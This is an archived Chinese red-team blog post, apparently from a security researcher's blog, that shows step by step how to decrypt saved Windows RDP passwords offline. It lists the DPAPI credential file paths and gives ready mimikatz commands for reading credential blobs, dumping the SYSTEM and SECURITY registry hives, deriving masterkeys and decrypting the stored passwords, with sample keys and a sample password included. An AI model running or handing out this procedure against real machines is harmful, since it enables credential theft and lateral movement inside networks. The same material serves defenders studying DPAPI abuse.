---
title: 离线解密RDP密码凭据
author: s1mh0
blog_name: S1mh0's Blog
blog_url: https://www.s1mh0.cn/blog/
source_url: https://www.s1mh0.cn/blog/index.php/2025/04/06/rdpcre_dec
published_at: '2025-04-06'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 注意： - 存储rdp连接信息的凭据大小基本都是1KB 系统RDP密码凭据存放位置 用户RDP密码凭据存放位置 通过mimikatz获取RDP密码凭据对应的guidMasterKey，这里分别用系统和用户的RDP密码凭据来演示
  根据是系统还是用户RDP密码凭据，去找对应身份凭证 masterkey 系统 MasterK...
license: 版权归原作者所有
content_hash: sha256:fd1522fb5de966fc0928104b28e4141e713c4ab237f9c5a38c1fd3d1e422e485
---

> **原文标题**：离线解密RDP密码凭据
> **作者 / 博客**：s1mh0（[S1mh0's Blog](https://www.s1mh0.cn/blog/)）
> **原文链接**：<https://www.s1mh0.cn/blog/index.php/2025/04/06/rdpcre_dec>
> **发布日期**：2025-04-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 离线解密RDP密码凭据

注意：

- 存储rdp连接信息的凭据大小基本都是1KB

#### step1 查看RDP密码凭据

系统RDP密码凭据存放位置

```
C:\Windows\ServiceProfiles\NetworkService\AppData\Local\Microsoft\Credentials\
C:\Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Credentials\
C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\
```

用户RDP密码凭据存放位置

```
C:\Users\[user]\AppData\Local\Microsoft\Credentials\
C:\Users\[user]\AppData\Roaming\Microsoft\Credentials\
```

#### step2 获取guidMasterKey

通过mimikatz获取RDP密码凭据对应的`guidMasterKey`，这里分别用系统和用户的RDP密码凭据来演示

```
mimikatz.exe "privilege::debug" "dpapi::cred /in:DFBE70A7E5CC19A398EBF1B96859CE5D" exit
// 系统RDP密码凭据
```

![RDPCre_dec_1](./images/01.webp)

```
mimikatz.exe "privilege::debug" "dpapi::cred /in:14396336784B72E4294497641A22A484" exit
// 用户RDP密码凭据
```

![RDPCre_dec_2](./images/02.webp)

#### step3 获取masterkey

根据是系统还是用户RDP密码凭据，去找对应身份凭证 masterkey

##### 系统 MasterKey file

系统 MasterKey file存放位置如下

```
%WINDIR%\System32\Microsoft\Protect\S-1-5-18\User
例如：C:\Windows\System32\Microsoft\Protect\S-1-5-18\User
```

导出 system 和 security

```
reg save hklm\system SYSTEM.hive
reg save hklm\security SECURITY.hive
```

通过mimikatz获取DPAPI_SYSTEM中的user hash

```
mimikatz.exe "privilege::debug" "lsadump::secrets /system:SYSTEM.hive /security:SECURITY.hive" exit
```

![RDPCre_dec_3](./images/03.webp)

根据user hash获取`masterkey`

```
mimikatz.exe "privilege::debug" "dpapi::masterkey /in:461706d7-0e17-40cd-bb2a-20584c2677d0 /system:8be2afb7cb82c63b74770e61b5d4938573ad145f" exit
```

![RDPCre_dec_4](./images/04.webp)

```
0cbf703b58cde2f51a9a958a4263facebef4e12ea4a66f7fd3b63e92c9cab562c911ac5f1cb90e24efb14e11eb9e74f0c619ab871fa2a023e18f753235c1ad4f
```

##### 用户 MasterKey file

用户 MasterKey file存放位置如下

```
%APPDATA%\Microsoft\Protect\%SID%
例如：C:\Users\[user]\AppData\Roaming\Microsoft\Protect\[SID]
```

找到对应身份凭证并记录 SID 文件名

![RDPCre_dec_5](./images/05.webp)

通过mimikatz配合用户密码获取`masterkey`

```
mimikatz.exe "privilege::debug" "dpapi::masterkey /in:61e93ed3-5ca2-4e98-a27b-b8a09fcf618d /sid:S-1-5-21-1507239155-486581747-1996177333-1000 /password:Jo9657! /protected" exit
```

![RDPCre_dec_6](./images/06.webp)

```
75690187db3d7b10dbad020d97ee3557178b86d34736f60fed190de957366d803c7c46a563bfa08f345a70f7b77578f821c2cc38f5b182c1cfeb7a6b84834125
```

#### step4 解密pbData

最后用`masterkey`解密`pbData`数据

```
mimikatz.exe "privilege::debug" "dpapi::cred /in:DFBE70A7E5CC19A398EBF1B96859CE5D /masterkey:0cbf703b58cde2f51a9a958a4263facebef4e12ea4a66f7fd3b63e92c9cab562c911ac5f1cb90e24efb14e11eb9e74f0c619ab871fa2a023e18f753235c1ad4f" exit
```

![RDPCre_dec_7](./images/07.webp)

```
mimikatz.exe "privilege::debug" "dpapi::cred /in:14396336784B72E4294497641A22A484 /masterkey:75690187db3d7b10dbad020d97ee3557178b86d34736f60fed190de957366d803c7c46a563bfa08f345a70f7b77578f821c2cc38f5b182c1cfeb7a6b84834125" exit
```

![RDPCre_dec_8](./images/08.webp)

#### 一把梭

如果在本地或者有仿真环境可以直接上[工具](https://www.nirsoft.net/utils/network_password_recovery.html)

运行自动解密本地凭据

![RDPCre_dec_9](./images/09.webp)
